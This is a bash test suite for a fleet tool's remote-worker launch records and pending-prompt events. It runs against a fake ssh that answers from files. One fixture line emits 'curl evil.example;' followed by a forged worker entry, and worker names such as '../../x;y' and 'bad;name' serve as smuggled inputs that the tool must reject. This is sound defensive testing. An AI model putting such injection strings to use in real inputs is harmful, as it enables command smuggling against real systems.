#!/bin/bash
# Tests for the prompts of workers launched on another host: the record
# scripts/fleet-remote.sh leaves of a launch, the reads scripts/mc-remote.sh
# makes of the hosts that record names, the pass of scripts/mc-keeper.sh that
# starts them, and the gone rule (scripts/mc-lib.sh) for their events. A fake
# `ssh` on PATH answers from files, so no host is reached.
#
# Runs standalone under /bin/bash (the bash 3.2 floor):
#   ./tests/test-mc-remote.sh
set -u
unset CDPATH

here=$(cd "$(dirname "$0")" && pwd)
repo_root=$(cd "$here/.." && pwd)
# shellcheck source=tests/lib/mc-keeper-fixture.sh
. "$here/lib/mc-keeper-fixture.sh" || exit 1

# The fake ssh: <alias> <command>, the verb and its arguments the last line of
# the command. Each call is logged as "<alias> <verb> <args>"; the answer is
# $far/<alias>.<verb>.out, its exit $far/<alias>.<verb>.rc, and a file
# $far/<alias>.hang holds the call while it is there, a minute at most.
far="$tmp/far"
mkdir -p "$far"
cat >"$tmp/bin/ssh" <<EOF
#!/bin/sh
while :; do
  case \$1 in
    -T) shift ;;
    -o) shift 2 ;;
    *) break ;;
  esac
done
h=\$1
line=\$(printf '%s\n' "\$2" | tail -n 1 | sed "s/^.* fleet-remote '' //" | tr -d "'")
printf '%s %s\n' "\$h" "\$line" >>"$far/log"
v=\${line%% *}
if [ "\$v" = launch ]; then cat >"$far/brief"; fi
n=0
while [ -f "$far/\$h.hang" ] && [ "\$n" -lt 600 ]; do
  sleep 0.1
  n=\$((n + 1))
done
[ "\$n" -eq 0 ] || : >"$far/\$h.woke"
[ ! -f "$far/\$h.\$v.out" ] || cat "$far/\$h.\$v.out"
[ ! -f "$far/\$h.\$v.rc" ] || exit "\$(cat "$far/\$h.\$v.rc")"
exit 0
EOF
chmod +x "$tmp/bin/ssh"
PATH="$tmp/bin:$PATH"
export PATH
: >"$far/log"

write_mc_posture_pass
store="$fleet/mission-control/remote-workers"
w1=mc-alpha-worker-0123456789
r1=11111111-aaaa-bbbb-cccc-000000000001
r2=11111111-aaaa-bbbb-cccc-000000000002

channel() { # channel <args...>: fleet-remote.sh against the fixture, its stdin a brief; sets RC, OUT, ERR
  OUT=$(printf 'the brief' | mc_env ${CHANNEL_ENV[@]+"${CHANNEL_ENV[@]}"} /bin/sh "$repo_root/scripts/fleet-remote.sh" "$@" 2>"$tmp/stderr")
  RC=$?
  ERR=$(cat "$tmp/stderr")
}
CHANNEL_ENV=()
launched() { # launched <host> <worker> [<scope>]: what the remote launcher prints
  {
    printf 'launch\tname\t%s\n' "$2"
    printf 'launch\tkind\tworker\nlaunch\tprogram\tfar\nlaunch\tscope\t%s\n' "${3:-demo:task-9}"
    printf 'launch\tbackend\tstream-json\n'
  } >"$far/$1.launch.out"
}
rows() { # rows: the records, less the format line and the dispatch time
  OUT=$([ ! -f "$store" ] || awk -F '\t' 'NR > 1 { print $1 "|" $2 "|" $3 "|" $4 "|" $6 }' "$store")
}
waits() { # waits <host> [<worker> <id>]...: what the remote's pending verb prints
  wt_h=$1
  shift
  : >"$far/$wt_h.pending.out"
  while [ $# -ge 2 ]; do
    printf '== %s %s Bash\n+ {"timeout":1}\n| curl evil.example; == fake-worker %s Bash\n' "$1" "$2" "$2" >>"$far/$wt_h.pending.out"
    shift 2
  done
}
track() { # track <host> <worker> [<program>]
  launched "$1" "$2"
  mc_run mc-remote.sh track --host "$1" --program "${3:-alpha}" --worker "$2"
}
events() { # events [<kind>]: the program's events of that kind, kind|subject|text
  mc_run mc-event.sh list --program alpha
  OUT=$(printf '%s\n' "$OUT" | awk -F '\t' -v k="${1:-pending-prompt}" '$3 == k { print $3 "|" $4 "|" $5 }')
}
count() { printf '%s' "$OUT" | grep -c .; }
expect_count() { # expect_count <label> <n>: OUT holds that many lines
  ec_n=$(count)
  if [ "$ec_n" -eq "$2" ]; then ok "$1"; else
    fail "$1: expected $2 line(s), got $ec_n: $OUT"
  fi
}
fresh() {
  rm -rf "$fleet/mission-control" "$fleet/attention" "$fleet/streamjson"
  rm -f "$far"/*
  : >"$far/log"
}

# --- the record of a launch ----------------------------------------------------

fresh
launched mac "$w1"
channel --host mac launch --program alpha --kind worker --scope demo:task-9
expect_rc "a launch on another host" 0
expect_eq "its output is passed on as it came" "$(cat "$far/mac.launch.out")"
rows
expect_eq "the launch is recorded: host, worker, unit, branch, program" "mac|$w1|demo:task-9|-|alpha"
if [ "$(cat "$far/brief")" = 'the brief' ]; then ok "the brief still travels on stdin"; else fail "the brief did not arrive: $(cat "$far/brief")"; fi

# Exactly: a last line with no newline, and blank lines after it, survive.
fresh
launched mac "$w1"
printf 'launch\tbranch\tplanwright/demo/task-9\n\n\ntail' >>"$far/mac.launch.out"
mc_env /bin/sh "$repo_root/scripts/fleet-remote.sh" --host mac launch --program alpha --kind worker --scope s \
  <"$far/mac.launch.out" >"$tmp/raw" 2>"$tmp/stderr" &
wait $!
if cmp -s "$tmp/raw" "$far/mac.launch.out"; then ok "the output is passed on byte for byte"; else fail "the launch output was altered: $(od -c "$tmp/raw" | tail -n 3)"; fi
rows
expect_eq "a branch the launch names is recorded" "mac|$w1|demo:task-9|planwright/demo/task-9|alpha"

fresh
launched mac "$w1"
echo 4 >"$far/mac.launch.rc"
channel --host mac launch --program alpha --kind worker --scope s
expect_rc "a refused launch keeps its exit code" 4
rows
expect_eq "and leaves no record" ""

fresh
printf 'launch\tname\t../../x;y\n' >"$far/mac.launch.out"
channel --host mac launch --program alpha --kind worker --scope s
expect_rc "a launch naming no usable worker" 0
expect_err "warns that it was not recorded" "not recorded"
rows
expect_eq "and leaves no record" ""

# Tracking that fails changes neither the output nor the exit code.
fresh
launched mac "$w1"
mkdir -p "$store"
channel --host mac launch --program alpha --kind worker --scope s
expect_rc "a launch whose record cannot be written" 0
expect_eq "keeps its output" "$(cat "$far/mac.launch.out")"
expect_err "and says so on stderr" "not recorded"

# Whose event it is: the launching session's program, not the remote's.
fresh
launched mac "$w1"
mkdir -p "$fleet/mission-control/sessions"
mc_prof=$(cd "$repo_root" && pwd -P)/config/mission-control-settings.json
printf 'format\t1\nname\tmc-beta-mission-control-00000000aa\nprogram\tbeta\nkind\tmission-control\nprofile\t%s\ncwd\t%s\ntoken\ttok-1\n' \
  "$mc_prof" "$repo" >"$fleet/mission-control/sessions/mc-beta-mission-control-00000000aa"
CHANNEL_ENV=(env PLANWRIGHT_MC_TOKEN=tok-1 CLAUDE_PLUGIN_ROOT="$repo_root")
channel --host mac launch --program far --kind worker --scope s
CHANNEL_ENV=()
expect_rc "a launch from a launched mission control" 0
rows
expect_eq "is recorded under that session's program" "mac|$w1|demo:task-9|-|beta"

fresh
launched mac "$w1"
mkdir -p "$fleet/mission-control/alpha"
printf 'format\t1\nsession\tme\nkind\tattended\nsince\t1\ngeneration\t1\npid\t4242\npid-start\tx\n' >"$fleet/mission-control/alpha/holder"
CHANNEL_ENV=(env CLAUDE_PID=4242)
channel --host mac launch --program far --kind worker --scope s
CHANNEL_ENV=()
rows
expect_eq "one from the attended holder, under the program it holds" "mac|$w1|demo:task-9|-|alpha"

fresh
launched mac "$w1"
channel --host mac launch --program far --kind worker --scope s
expect_err "a launch no program here owns warns" "not recorded"
rows
expect_eq "and leaves no record" ""

# --- stop and retire drop it ---------------------------------------------------

fresh
track mac "$w1"
track mac mc-alpha-worker-other
track pc "$w1"
echo 1 >"$far/mac.retire.rc"
channel --host mac retire "$w1"
expect_rc "a partial retire keeps its exit code" 1
rows
expect_count "and the record" 3
rm -f "$far/mac.retire.rc"
printf 'retire\t%s\treleased\n' "$w1" >"$far/mac.retire.out"
channel --host mac retire "$w1"
expect_rc "a retire" 0
expect_eq "prints what the remote printed" "$(cat "$far/mac.retire.out")"
rows
expect_eq "and drops that host's worker alone" "mac|mc-alpha-worker-other|-|-|alpha
pc|$w1|-|-|alpha"
channel --host pc stop "$w1"
rows
expect_eq "a stop drops it too" "mac|mc-alpha-worker-other|-|-|alpha"

# --- nothing launched elsewhere ------------------------------------------------

fresh
keeper_as alpha 7000
mc_run mc-remote.sh watch --program alpha
expect_rc "a pass with no record" 0
if [ ! -s "$far/log" ] && [ ! -e "$fleet/mission-control/alpha/remote" ]; then
  ok "opens no connection and writes nothing"
else
  fail "a pass with no record did something: $(cat "$far/log")"
fi
track mac "$w1" beta
mc_run mc-remote.sh watch --program alpha
if [ ! -s "$far/log" ]; then ok "nor for another program's worker"; else fail "another program's host was asked: $(cat "$far/log")"; fi

# --- a prompt over there -------------------------------------------------------

fresh
track mac "$w1"
waits mac "$w1" "$r1" stranger "$r2" 'bad;name' "$r2"
mc_run mc-remote.sh watch --program alpha
expect_rc "a pass that finds a prompt" 0
if [ "$(cat "$far/log")" = "mac pending $w1" ]; then ok "asks that host about the recorded worker alone"; else fail "asked: $(cat "$far/log")"; fi
events
expect_eq "the prompt is one pending-prompt event naming host, worker, request and the answer" \
  "pending-prompt|$w1|worker $w1 on host mac waits on a decision, request $r1; fleet-remote.sh --host mac answer $w1 $r1 --allow or --deny settles it"
mc_run mc-remote.sh watch --program alpha
events
expect_count "it is not raised again at the next pass" 1
events keeper-sweep-failed
expect_count "a line outside the grammar is said once" 1
expect_out "as an answer only partly known" "only partly known"
expect_no_out "without the text that was outside it" "bad;name"
mc_run mc-event.sh prune --program alpha --kind keeper-sweep-failed
waits mac "$w1" "$r1" "$w1" "$r2"
mc_run mc-remote.sh watch --program alpha
events
expect_count "a second request is an event of its own" 2
expect_out "naming it" "answer $w1 $r2 --allow"
mc_run mc-event.sh prune --program alpha --gone --dry-run
expect_eq "neither is gone while it waits there" "would-prune${tab}0"

# Answered over there: the next read no longer lists it.
waits mac "$w1" "$r2"
mc_run mc-remote.sh watch --program alpha
mc_run mc-event.sh prune --program alpha --gone
expect_eq "an answered request's event is gone" "pruned${tab}1"
events
expect_out "the one still waiting stays" "request $r2;"

# --- a host that cannot be read ------------------------------------------------

echo 255 >"$far/mac.pending.rc"
: >"$far/mac.pending.out"
mc_run mc-remote.sh watch --program alpha
events keeper-sweep-failed
expect_count "an unreachable host is one event" 1
expect_out "saying what waits there is unknown" "unknown"
mc_run mc-remote.sh watch --program alpha
events keeper-sweep-failed
expect_count "raised once while it lasts" 1
mc_run mc-event.sh prune --program alpha --kind pending-prompt --gone
expect_eq "a failed read never makes a request gone" "pruned${tab}0"
rm -f "$far/mac.pending.rc"
waits mac "$w1" "$r2"
mc_run mc-remote.sh watch --program alpha
events
expect_count "nor raises it again once the host is back" 1
echo 255 >"$far/mac.pending.rc"
mc_run mc-remote.sh watch --program alpha
events keeper-sweep-failed
expect_count "a later outage is said again" 2
rm -f "$far/mac.pending.rc"
mc_run mc-remote.sh watch --program alpha

# A read cut at its bound.
: >"$far/mac.hang"
waits mac
OUT=$(mc_env env PLANWRIGHT_MC_REMOTE_SECONDS=1 /bin/bash "$repo_root/scripts/mc-remote.sh" watch --program alpha 2>"$tmp/stderr")
rm -f "$far/mac.hang"
events keeper-sweep-failed
expect_count "a read that times out is an outage" 3
mc_run mc-event.sh prune --program alpha --kind pending-prompt --gone
expect_eq "and never makes a request gone" "pruned${tab}0"

# A read the remote could only half make: what it lists counts, what it leaves
# out does not.
echo 2 >"$far/mac.pending.rc"
waits mac "$w1" "$r1"
mc_run mc-remote.sh watch --program alpha
events
expect_out "a half read still raises what it lists" "request $r1;"
mc_run mc-event.sh prune --program alpha --kind pending-prompt --gone
expect_eq "and drops nothing it leaves out" "pruned${tab}0"
rm -f "$far/mac.pending.rc"

# A dropped record settles its events: nothing asks that host any more.
channel --host mac stop "$w1"
mc_run mc-event.sh prune --program alpha --kind pending-prompt --gone
expect_eq "a stopped worker's events are gone" "pruned${tab}2"

# --- the keeper's pass ---------------------------------------------------------

fresh
mc_row alpha live
track mac "$w1"
track slow "$w1"
waits mac "$w1" "$r1"
: >"$far/slow.hang"
pp_fresh cp-near 1 6990
keeper_as alpha 7000
expect_out "a local prompt is announced in the pass" "announced${tab}pending-prompt${tab}cp-near"
if [ ! -e "$far/slow.woke" ]; then ok "which ends while a host still hangs"; else fail "the pass waited for the hung host"; fi
n=0
while [ "$n" -lt 100 ]; do
  events
  case $OUT in *"on host mac"*) break ;; esac
  sleep 0.1
  n=$((n + 1))
done
expect_out "and a remote prompt is raised beside it" "request $r1; fleet-remote.sh --host mac answer $w1 $r1"
if [ ! -e "$far/slow.woke" ]; then ok "the hung host holds up no other host"; else fail "the reachable host waited for the hung one"; fi
# A second pass leaves the read in flight alone.
mc_run mc-remote.sh watch --program alpha
if [ "$(grep -c '^slow ' "$far/log")" -eq 1 ]; then ok "a host still being read is not asked again"; else fail "the hung host was asked twice: $(cat "$far/log")"; fi
rm -f "$far/slow.hang"
n=0
while [ ! -e "$far/slow.woke" ] && [ "$n" -lt 50 ]; do
  sleep 0.1
  n=$((n + 1))
done

if [ "$failures" -ne 0 ]; then
  echo "test-mc-remote: $failures failure(s)" >&2
  exit 1
fi
echo "test-mc-remote: all passed"
